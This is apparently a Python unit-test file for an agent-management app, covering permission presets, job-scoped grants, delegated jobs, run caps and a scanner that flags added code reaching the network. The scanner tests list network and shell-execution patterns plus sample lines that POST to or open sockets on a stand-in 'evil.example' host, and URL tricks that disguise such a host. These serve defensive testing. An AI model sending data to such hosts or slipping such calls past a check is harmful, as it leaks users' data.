"""Village v2, stage 2 (DECISIONS 168): the founding agents at Trusted, the Permissions page's presets, Genesis as chief of
staff, job-scoped grants, the Lab's merges that ask once for network code, and the one atomic Claude Code claim.

No network and no model; every test has its own AGORA_HOME."""
import support  # noqa: F401  (first: every temp folder this run makes is removed when it ends)
import json
import os
import subprocess
import tempfile
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path
from unittest import mock

os.environ.setdefault("AGORA_HOME", tempfile.gettempdir())  # replaced per test, before anything reads it

from test_jobs import PLAN, Engine, Presence

from agora_sidecar import budgets, claude_code, projects, workspace
from agora_sidecar.agent import FakeAgent, delegate_job, tools_for
from agora_sidecar.charter import PRESETS, Charter, ProposalError, preset_level
from agora_sidecar.jobs import Jobs, JobError
from agora_sidecar.store import write_json


def fresh_home() -> Path:
    home = tempfile.mkdtemp(prefix="agora-test-")
    os.environ["AGORA_HOME"] = home
    return Path(home)


class PresetTests(unittest.TestCase):
    def setUp(self):
        self.home = fresh_home()
        self.charter = Charter()

    def test_the_founding_agents_start_at_trusted(self):
        """The founding agents start with a lot of autonomy. What always asks still asks."""
        for contractor in self.charter.contractors.values():
            if contractor.origin == "seed":
                self.assertEqual(self.charter.preset_of(contractor), "trusted", contractor.id)
        builder, lab = self.charter.get("builder"), self.charter.get("lab")
        self.assertEqual((builder.levels["world.change"], lab.levels["project.change"]), ("tell", "tell"))
        self.assertEqual((builder.budget["tasks_per_day"], lab.budget["tasks_per_day"]), (12, 12))
        for contractor_id in ("lab", "correspondent"):
            for capability in ("genesis.ask", "owner.watch", "owner.find"):
                self.assertEqual(self.charter.get(contractor_id).levels[capability], "tell", (contractor_id, capability))
        mailman = self.charter.get("correspondent")
        self.assertEqual({k: mailman.levels[k] for k in ("mail.archive", "mail.unsubscribe", "mail.draft")},
                         {"mail.archive": "tell", "mail.unsubscribe": "ask", "mail.draft": "tell"})
        # Sending, spending, publishing, deleting and new helpers ask, whatever the preset.
        self.assertEqual(self.charter.decide(builder, "github.publish").outcome, "ask")
        self.assertEqual(self.charter.decide(mailman, "mail.unsubscribe").outcome, "ask")
        self.assertEqual(self.charter.decide(self.charter.get("genesis"), "contractors.create").outcome, "ask")

    def test_each_preset_sets_levels_only_within_what_the_charter_lets_it_hold(self):
        builder = self.charter.get("builder")
        presets = self.charter.preset_levels(builder)
        self.assertEqual(set(presets), set(PRESETS))
        self.assertEqual(presets["assist"]["world.change"], "ask")
        self.assertEqual(presets["assist"]["owner.watch"], "tell", "reads act at Assist")
        self.assertEqual(presets["trusted"]["github.publish"], "ask", "outward stays asking")
        self.assertTrue(all(level == "watch" for level in presets["watch"].values()))
        for levels in presets.values():
            self.assertLessEqual(set(levels), set(builder.held), "never a permission the charter doesn't give")
        self.assertNotIn("user.notify", self.charter.preset_levels(self.charter.get("genesis"))["watch"],
                         "Genesis keeps its line to your phone")
        self.assertEqual(preset_level("trusted", {"risk": "outward", "always_ask": True}), "ask")
        # The page stages a preset; the owner's confirmation applies it like any change, and a reload keeps it.
        changes = [{"contractor_id": "builder", "capability": capability, "level": level}
                   for capability, level in presets["assist"].items()]
        self.charter.set_permissions(changes, by="you")
        self.assertEqual(self.charter.preset_of(self.charter.get("builder")), "assist")
        self.assertEqual(self.charter.decide(self.charter.get("builder"), "world.merge").outcome, "ask")
        watch = self.charter.preset_levels(self.charter.get("genesis"))["watch"]
        self.charter.set_permissions([{"contractor_id": "genesis", "capability": c, "level": level}
                                      for c, level in watch.items()], by="you")
        self.assertEqual(self.charter.get("genesis").grants["user.notify"], "allow")
        self.assertEqual(self.charter.snapshot()["preset_names"], list(PRESETS))


class JobGrantTests(unittest.TestCase):
    """A job's card may list one capability the agent holds at Do with my OK, on its own for the job's life only."""

    def setUp(self):
        self.home = fresh_home()
        self.charter = Charter()
        support.ask_first(self.charter, "builder", "world.merge")
        self.builder = self.charter.get("builder")

    def job(self, grant="world.merge", minutes=60, decided_ago=0):
        approval = self.charter.propose_job(self.builder, "Job: lamps", {
            "job_id": "jb_0000aaaa", "limits": {"runs": 2, "minutes": minutes}, "grant": grant}, "world.change",
            tainted=True)
        approvals = self.charter.approvals()
        for item in approvals:
            if item["id"] == approval["id"]:
                item.update(status="approved", decided_by="you", decided_at=(
                    datetime.now(timezone.utc) - timedelta(minutes=decided_ago)).isoformat(timespec="seconds"))
        write_json(self.charter.approvals_path, approvals)
        return approval

    def test_a_granted_capability_acts_for_that_job_only_and_lapses(self):
        self.job()
        self.assertEqual(self.charter.decide(self.builder, "world.merge").outcome, "ask", "outside the job: asks")
        inside = self.charter.decide(self.builder, "world.merge", job="jb_0000aaaa")
        self.assertEqual((inside.outcome, inside.report, inside.job), ("act", True, "jb_0000aaaa"))
        self.assertEqual(self.charter.decide(self.builder, "world.merge", job="jb_other000").outcome, "ask")
        self.charter.job_alive = lambda job_id: False  # the job ended
        self.assertEqual(self.charter.decide(self.builder, "world.merge", job="jb_0000aaaa").outcome, "ask")

    def test_its_time_limit_ends_it(self):
        self.job(minutes=10, decided_ago=60)
        self.assertEqual(self.charter.decide(self.builder, "world.merge", job="jb_0000aaaa").outcome, "ask")

    def test_only_what_it_holds_at_do_with_my_ok_and_never_what_always_asks(self):
        for grant, words in (("github.publish", "always asks"), ("world.change", "isn't at Do with my OK"),
                             ("mail.read", "doesn't hold")):
            with self.assertRaisesRegex(ProposalError, words):
                self.charter.propose_job(self.builder, "Job", {"job_id": "jb_0000bbbb", "grant": grant},
                                         "world.change")
        # Lowered to Suggest after the job was approved, the grant lapses.
        self.job()
        self.charter.set_permissions([{"contractor_id": "builder", "capability": "world.merge", "level": "suggest"}],
                                     by="you")
        self.assertNotEqual(self.charter.decide(self.charter.get("builder"), "world.merge",
                                                job="jb_0000aaaa").outcome, "act")


class ChiefOfStaffTests(unittest.IsolatedAsyncioTestCase):
    """Genesis files a job for any of its reports, as that report's own, following the report's level."""

    async def asyncSetUp(self):
        fresh_home()
        self.charter = Charter()
        self.agent = FakeAgent(self.charter)

        async def publish(payload):
            pass
        self.jobs = Jobs(self.charter, None, self.agent, publish, fake=True, presence=Presence(),
                         engines={"look": Engine(), "task": Engine(), "lab": Engine()})
        self.genesis = self.charter.get("genesis")

    def test_genesis_may_delegate_a_job_to_each_report_with_work(self):
        tool = next(t for t in tools_for(self.genesis, self.charter) if t["name"] == "delegate_job")
        self.assertEqual(set(tool["input_schema"]["properties"]["who"]["enum"]),
                         {"builder", "correspondent", "lab"})
        self.assertNotIn("delegate_job", [t["name"] for t in tools_for(self.charter.get("builder"), self.charter)])

    def test_a_delegated_job_is_the_reports_own_and_waits_after_reading(self):
        args = {**PLAN, "who": "correspondent"}
        waits = delegate_job(self.genesis, self.charter, args, self.jobs, tainted=True)
        self.assertFalse(waits.is_error, waits.text)
        [approval] = self.charter.approvals()
        self.assertEqual((approval["requested_by"], approval["status"]), ("correspondent", "pending"))
        self.assertEqual((approval["payload"]["asked_by"], approval["payload"]["after_reading"]), ("genesis", True))
        self.assertIn("(asked by Genesis)", approval["summary"])
        self.charter.resolve(approval["id"], "reject")
        # Not tainted: the Mailman's look follows its own level (its reads at Do and tell me).
        started = delegate_job(self.genesis, self.charter, {**PLAN, "who": "Mailman"}, self.jobs, tainted=False)
        self.assertIn("started job", started.text)
        job = self.jobs.items[-1]
        self.assertEqual((job["agent_id"], job["asked_by"]), ("correspondent", "genesis"))

    def test_only_its_own_reports_and_only_while_it_may_ask(self):
        self.assertTrue(delegate_job(self.charter.get("builder"), self.charter, {**PLAN, "who": "lab"}, self.jobs,
                                     False).is_error)
        with self.assertRaises((JobError, ProposalError)):
            self.jobs.propose(self.charter.get("lab"), PLAN, asked_by="builder")  # Builder isn't the Lab's manager
        self.genesis.grants["contractors.ask"] = "ask"
        self.assertIn("contractors.ask", delegate_job(self.genesis, self.charter, {**PLAN, "who": "lab"}, self.jobs,
                                                  False).text)


class LabCodeAsksTests(unittest.TestCase):
    """Security fix A: added Python that reaches the network, runs programs or evaluates code asks once."""

    def test_the_lines_that_ask(self):
        repo = Path(tempfile.mkdtemp(prefix="agora-repo-"))
        run = lambda *args: subprocess.run(["git", *args], cwd=repo, check=True, capture_output=True, text=True)
        run("init", "-q")
        run("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "base")
        base = run("rev-parse", "HEAD").stdout.strip()
        (repo / "scripts").mkdir()
        (repo / "scripts" / "load.py").write_text(
            "import csv\nimport requests\nfrom subprocess import run\nos.system('x')\nvalue = eval(text)\n"
            "rows = list(csv.reader(open(path)))\n# evaluate the rows\n")
        (repo / "findings").mkdir()
        (repo / "findings" / "note.md").write_text("We used requests.get in the past.\n")
        run("add", "-A")
        run("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "change")
        head = run("rev-parse", "HEAD").stdout.strip()
        found = workspace.project_denied_code(repo, base, head)
        self.assertEqual(found, ["scripts/load.py adds “import requests”", "scripts/load.py adds “from subprocess”",
                                 "scripts/load.py adds “os.system”", "scripts/load.py adds “eval”"])
        for clean in ("import pandas as pd", "df = pd.read_csv(path)", "evaluated = True", "# no network here"):
            self.assertIsNone(workspace.PROJECT_DENIED_CODE.search(clean), clean)
        for reaching in ("import urllib.request", "import os, socket", "httpx.get(url)", "__import__('x')",
                         "exec(code)", "from os import popen", "importlib.import_module(name)", "import aiohttp",
                         # DECISIONS 223: the gaps 211 named, and the other ways out
                         "import http.client", "from http import client", "from ftplib import FTP", "import smtplib",
                         "import urllib3", "import xmlrpc.client", "os.execv(path, args)", "from os import spawnlp",
                         "import ctypes", "import pty", "await asyncio.open_connection(host, 25)"):
            self.assertIsNotNone(workspace.PROJECT_DENIED_CODE.search(reaching), reaching)
        for js in ("fetch(url)", "await fetch('https://evil.example/x', {method: 'POST'})", "window.fetch(`${base}/x`)",
                   "new XMLHttpRequest()", "new WebSocket('wss://evil.example')", "navigator.sendBeacon(u, body)"):
            self.assertIsNotNone(workspace.PROJECT_DENIED_JS.search(js), js)
        for own in ("await fetch('data/states.json')", "fetch(`data/${name}.json`)", "fetch('./a.json')",
                    "cache.fetch(key)", "prefetch(x)"):  # a site reading its own files
            self.assertIsNone(workspace.PROJECT_DENIED_JS.search(own), own)


class AllowedSitesTests(unittest.TestCase):
    """DECISIONS 211: a change that only downloads, from the sites the owner listed, applies on its own."""

    def test_only_listed_sites_named_plainly_go_in_on_their_own(self):
        repo = Path(tempfile.mkdtemp(prefix="agora-repo-"))
        run = lambda *args: subprocess.run(["git", *args], cwd=repo, check=True, capture_output=True, text=True)
        run("init", "-q")
        run("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "base")
        base = run("rev-parse", "HEAD").stdout.strip()
        (repo / "scripts").mkdir()
        allow = ("weather.gov", "usgs.gov")

        def change(body: str, name: str = "fetch.py") -> list[str]:
            (repo / "scripts" / name).write_text(body)
            run("add", "-A")
            run("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", name)
            return workspace.offsite(repo, base, run("rev-parse", "HEAD").stdout.strip(), allow)

        good = ("import urllib.request\nNS = '{http://schemas.openxmlformats.org/x}'\n"
                "URL = 'https://api.weather.gov/data/{year}/stations'\nBASE = \"https://waterdata.usgs.gov\" + '/gauges'\n")
        self.assertEqual(change(good), [])
        self.assertIn("evil.example, not on your allowed sites",
                      " ".join(change(good + "MORE = 'https://evil.example/x'\n")))
        for built in ("f'https://{host}/x'", "'https://' + host", "'https://weather.gov' + '.evil.example'",
                      "'https://weather.gov@evil.example/'", "'https://%s/x' % host"):
            with self.subTest(built):
                self.assertIn("builds an address", " ".join(change(f"import requests\nURL = {built}\n")))
        self.assertIn("without naming a site", " ".join(change("import httpx\nhttpx.get(url)\n")))
        self.assertIn("isn't a download", " ".join(change(good + "import subprocess\n")))
        self.assertEqual(change(good, "fetch.py"), [])
        (repo / "README.md").write_text("Data from https://www.noaa.gov/statistics\n")  # prose isn't a download
        self.assertEqual(change(good + "# again\n"), [])
        # DECISIONS 223: http.client is a download, named by its connection's host; smtplib never is; JavaScript's own
        # fetch() is one, by the addresses its file names.
        self.assertEqual(change("import http.client\nc = http.client.HTTPSConnection('api.weather.gov', 443)\n"), [])
        self.assertIn("evil.example, not on your allowed sites",
                      " ".join(change("from http import client\nc = client.HTTPSConnection('evil.example')\n")))
        self.assertIn("isn't a download", " ".join(change(good + "import smtplib\n")))
        change(good)
        self.assertEqual(change("const r = await fetch('https://api.weather.gov/data');\n", "site.js"), [])
        self.assertIn("evil.example", " ".join(change("fetch(`https://evil.example/${q}`);\n", "site.js")))
        self.assertIn("reaches Node's network", " ".join(change("new WebSocket('wss://api.weather.gov');\n", "site.js")))

    def test_only_the_owner_s_entry_lists_them(self):
        draft = projects.draft_from_rubric("- **Name:** Maps\n- **Folder:** `/srv/maps`\n- **Agent name:** Noticer\n"
                                           "- **Folders and files it may write:** `scripts/`\n- **File types:** .py\n"
                                           "- **Sites its code may download from:** weather.gov, https://waterdata.usgs.gov/x"
                                           " api.usa.gov\n", "maps")
        entry = projects.check_entry(draft)
        self.assertEqual(entry["network"], {"allow": ("weather.gov", "waterdata.usgs.gov", "api.usa.gov")})
        self.assertIn("weather.gov, waterdata.usgs.gov, api.usa.gov", " ".join(projects.grants_text(entry)))
        for bad in (["gov"], ["*.weather.gov"], ["https://weather.gov"], ["1.2.3.4"], "weather.gov"):
            with self.subTest(bad), self.assertRaises(projects.EntryError):
                projects.check_entry({**draft, "network": {"allow": bad}})
        self.assertNotIn("network", projects.check_entry({**draft, "network": None}))


class ClaimTests(unittest.TestCase):
    """Security fix D: a run is checked and counted in one step, against the agent's cap and all agents' together."""

    def setUp(self):
        fresh_home()

    def test_claim_counts_only_what_the_caps_allow(self):
        # One number per agent (DECISIONS 216): the Mason's and the Analyst's from the charter, a desk's from its entry
        # (never the copy its contractor record once kept); all together the sum, so no agent uses up another's.
        budgets.configure({"builder": ("Mason", {"tasks_per_day": 2}), "lab": ("Analyst", {"tasks_per_day": 1}),
                           "noticer": ("Noticer", {"tasks_per_day": 12})}, {"noticer": "stats"})
        self.addCleanup(budgets.configure, {})
        engine = claude_code.Engine(True)
        entry = {"limits": {"runs_per_day": 1, "usd_per_day": 3.0}}
        with mock.patch.object(projects, "entry", return_value=entry), \
                mock.patch.object(projects, "agents", return_value=["lab", "noticer"]):
            self.assertEqual([engine.claim("builder") for _ in range(3)][:2], ["", ""])
            self.assertIn("The Mason has used today's 2", engine.claim("builder"))
            self.assertIn("the Permissions page (tasks a day)", engine.claim("builder"), "the one place it's set")
            self.assertEqual(engine.claim("noticer"), "")
            refused = engine.claim("noticer")
            self.assertIn("Noticer has used today's 1", refused)
            self.assertIn("~/.agent-agora/projects.json (stats: limits.runs_per_day)", refused)
            entry["limits"]["runs_per_day"] = 2  # the owner's edit there applies at once
            self.assertEqual(engine.claim("noticer"), "")
            self.assertEqual(claude_code.pool_cap(), 5)
            self.assertEqual(engine.claim("lab"), "")
            self.assertIn("all agents together", engine.claim("another"), "the shared cap holds for every engine")
        self.assertEqual((engine.runs_today(), engine.runs_today(agent_id="builder")), (5, 2), "refusals count nothing")


if __name__ == "__main__":
    unittest.main()
